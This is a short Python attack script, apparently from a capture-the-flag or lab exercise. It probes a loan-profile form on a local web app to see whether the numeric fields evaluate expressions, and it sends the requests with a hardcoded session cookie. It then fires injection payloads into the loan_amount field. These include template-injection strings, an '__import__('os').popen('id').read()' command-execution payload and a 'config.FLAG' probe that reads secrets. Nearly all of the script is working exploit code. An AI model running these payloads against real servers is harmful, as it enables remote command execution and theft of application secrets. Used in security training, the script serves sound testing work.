import requests

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "name": "John",
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def submit(field, value):
    data = BASE_DATA.copy()
    data[field] = value
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code, len(r.text), r.headers.get('Location', '')
    except Exception as e:
        return None, None, str(e)

print("[*] Testing numeric expression evaluation in loan_amount...")
tests = [
    ("baseline_49", "49"),
    ("expr_7mul7", "7*7"),
    ("expr_7plus42", "7+42"),
    ("expr_98div2", "98/2"),
    ("expr_paren", "(7*7)"),
    ("baseline_10000", "10000"),
    ("expr_100mul100", "100*100"),
    ("expr_eval_check", "2**10"),
]

for name, val in tests:
    status, length, loc = submit("loan_amount", val)
    print(f"  {name:<20} loan_amount={val:<15} -> {status} len={length} loc={loc}")

# If 7*7 and 49 give same response, expressions ARE evaluated
# Now check if the evaluated result appears on /home page
HOME_URL = "http://127.0.0.1:32789/home"

def submit_and_check_home(field, value):
    data = BASE_DATA.copy()
    data[field] = value
    r1 = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
    if r1.status_code == 302:
        r2 = requests.get(HOME_URL, cookies=COOKIE, timeout=10)
        return r1.status_code, r2.text
    return r1.status_code, r1.text

print("\n[*] Checking /home for rendered values from numeric fields...")
for field in ["loan_amount", "loan_term_months", "monthly_payment"]:
    for val in ["49", "7*7"]:
        status, body = submit_and_check_home(field, val)
        # Look for the value in the home page
        has_49 = ">49<" in body or "> 49 <" in body
        has_expr = "7*7" in body
        print(f"  {field}={val:<8} -> status={status} has_49={has_49} has_expr={has_expr}")

# Critical test: if loan_amount evaluates expressions, 
# try injecting SSTI via math context
print("\n[*] Testing SSTI in numeric evaluation context...")
ssti_tests = [
    ("int_cast_ssti", "int('{{7*7}}')"),
    ("float_cast_ssti", "float('{{7*7}}')"),
    ("eval_ssti", "__import__('os').popen('id').read()"),
    ("config_in_math", "config.FLAG"),
]
for name, val in ssti_tests:
    status, length, loc = submit("loan_amount", val)
    print(f"  {name:<20} -> {status} len={length}")

print("\n[*] Done.")
